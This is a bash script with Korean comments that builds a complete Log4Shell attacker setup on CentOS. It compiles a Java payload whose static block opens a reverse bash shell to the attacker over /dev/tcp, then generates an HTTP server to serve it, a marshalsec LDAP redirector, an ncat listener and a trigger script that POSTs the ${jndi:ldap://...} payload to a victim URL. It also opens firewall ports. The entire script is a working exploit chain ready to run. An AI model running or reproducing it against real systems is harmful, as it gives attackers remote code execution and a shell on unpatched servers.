#!/bin/bash
# Log4Shell 공격자 환경 세팅 스크립트 (CentOS)
# 사용법: sudo ./setup.sh <공격자IP> <피해자URL>
# 예시:   sudo ./setup.sh 192.168.1.100 http://192.168.1.200:8081/logs

set -e

ATTACKER_IP="${1}"
VICTIM_URL="${2:-http://localhost:8081/logs}"

LDAP_PORT=1389
HTTP_PORT=8888
SHELL_PORT=4444

# ── 색상 ────────────────────────────────────────────────────────────
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'
info()    { echo -e "${GREEN}[*]${NC} $1"; }
warn()    { echo -e "${YELLOW}[!]${NC} $1"; }
section() { echo -e "\n${RED}[+]${NC} $1"; }

# ── IP 확인 ─────────────────────────────────────────────────────────
if [ -z "$ATTACKER_IP" ]; then
    echo "사용법: $0 <공격자IP> [피해자URL]"
    echo "예시:   $0 192.168.1.100 http://192.168.1.200:8081/logs"
    exit 1
fi

section "공격자 환경 설치 시작"
info "공격자 IP  : $ATTACKER_IP"
info "피해자 URL : $VICTIM_URL"
info "LDAP 포트  : $LDAP_PORT"
info "HTTP 포트  : $HTTP_PORT"
info "쉘 포트    : $SHELL_PORT"

WORK_DIR="$(cd "$(dirname "$0")" && pwd)"
cd "$WORK_DIR"

# ── 1. 의존성 설치 ───────────────────────────────────────────────────
section "의존성 설치 (Java, Maven, git, python3, ncat)"

if command -v dnf &>/dev/null; then
    PKG="dnf"
else
    PKG="yum"
fi

$PKG install -y java-1.8.0-openjdk-devel maven git python3 nmap-ncat 2>/dev/null || \
$PKG install -y java-11-openjdk-devel maven git python3 nmap-ncat

info "Java 버전: $(java -version 2>&1 | head -1)"

# ── 2. marshalsec 빌드 ──────────────────────────────────────────────
section "marshalsec 빌드 (LDAP 리다이렉트 서버)"

if [ ! -f "marshalsec.jar" ]; then
    if [ ! -d "marshalsec" ]; then
        git clone https://github.com/mbechler/marshalsec.git
    fi
    cd marshalsec
    mvn clean package -q -DskipTests
    cp target/marshalsec-0.0.3-SNAPSHOT-all.jar ../marshalsec.jar
    cd ..
    info "marshalsec.jar 빌드 완료"
else
    info "marshalsec.jar 이미 존재, 스킵"
fi

# ── 3. Exploit.java 작성 및 컴파일 ──────────────────────────────────
section "악성 페이로드 컴파일 (리버스쉘)"

cat > Exploit.java << EOF
public class Exploit {
    static {
        try {
            String[] cmd = {
                "/bin/bash", "-c",
                "bash -i >& /dev/tcp/${ATTACKER_IP}/${SHELL_PORT} 0>&1"
            };
            Runtime.getRuntime().exec(cmd);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
EOF

# Java 8 바이트코드로 컴파일 (피해자 JVM 호환)
javac -source 8 -target 8 Exploit.java 2>/dev/null || javac Exploit.java
info "Exploit.class 컴파일 완료"

# ── 4. 실행 스크립트 생성 ────────────────────────────────────────────
section "실행 스크립트 생성"

# HTTP 서버 (Exploit.class 서빙)
cat > start_http.sh << EOF
#!/bin/bash
echo "[HTTP] Exploit.class 서버 시작 - 포트 ${HTTP_PORT}"
cd "${WORK_DIR}"
python3 -m http.server ${HTTP_PORT}
EOF

# LDAP 서버 (marshalsec)
cat > start_ldap.sh << EOF
#!/bin/bash
echo "[LDAP] marshalsec 시작 - 포트 ${LDAP_PORT}"
echo "[LDAP] 콜백 → http://${ATTACKER_IP}:${HTTP_PORT}/#Exploit"
cd "${WORK_DIR}"
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer \
    "http://${ATTACKER_IP}:${HTTP_PORT}/#Exploit" ${LDAP_PORT}
EOF

# 리버스쉘 리스너
cat > start_listener.sh << EOF
#!/bin/bash
echo "[NC] 리버스쉘 대기 중 - 포트 ${SHELL_PORT}"
ncat -lvnp ${SHELL_PORT}
EOF

# 공격 트리거 (피해자에게 페이로드 전송)
cat > trigger.sh << EOF
#!/bin/bash
VICTIM_URL="${VICTIM_URL}"
PAYLOAD="\${jndi:ldap://${ATTACKER_IP}:${LDAP_PORT}/exploit}"

echo "[*] 페이로드 전송: \$PAYLOAD"
echo "[*] 대상: \$VICTIM_URL"

curl -s -X POST "\$VICTIM_URL" \\
    -H 'Content-Type: text/plain' \\
    -d "1.2.3.4 - - [\$(date '+%d/%b/%Y:%H:%M:%S %z')] \\"GET / HTTP/1.1\\" 200 512 \\"-\\" \\"\$PAYLOAD\\""

echo ""
echo "[*] 전송 완료 — 리스너에서 쉘 연결 확인"
EOF

chmod +x start_http.sh start_ldap.sh start_listener.sh trigger.sh

# ── 5. 방화벽 포트 오픈 ─────────────────────────────────────────────
section "방화벽 포트 오픈"

if command -v firewall-cmd &>/dev/null; then
    firewall-cmd --add-port=${LDAP_PORT}/tcp --permanent 2>/dev/null
    firewall-cmd --add-port=${HTTP_PORT}/tcp --permanent 2>/dev/null
    firewall-cmd --add-port=${SHELL_PORT}/tcp --permanent 2>/dev/null
    firewall-cmd --reload 2>/dev/null
    info "firewalld 포트 오픈 완료"
else
    warn "firewalld 없음 — 필요시 수동으로 포트 열어주세요"
fi

# ── 완료 ────────────────────────────────────────────────────────────
echo ""
echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}  설치 완료${NC}"
echo -e "${GREEN}========================================${NC}"
echo ""
echo "실행 순서 (터미널 3개 열어서):"
echo ""
echo -e "  ${YELLOW}터미널 1${NC} — 리버스쉘 리스너"
echo "  ./start_listener.sh"
echo ""
echo -e "  ${YELLOW}터미널 2${NC} — HTTP 서버 (class 파일 서빙)"
echo "  ./start_http.sh"
echo ""
echo -e "  ${YELLOW}터미널 3${NC} — LDAP 서버"
echo "  ./start_ldap.sh"
echo ""
echo -e "  ${YELLOW}터미널 4${NC} — 페이로드 전송"
echo "  ./trigger.sh"
echo ""
echo "페이로드: \${jndi:ldap://${ATTACKER_IP}:${LDAP_PORT}/exploit}"
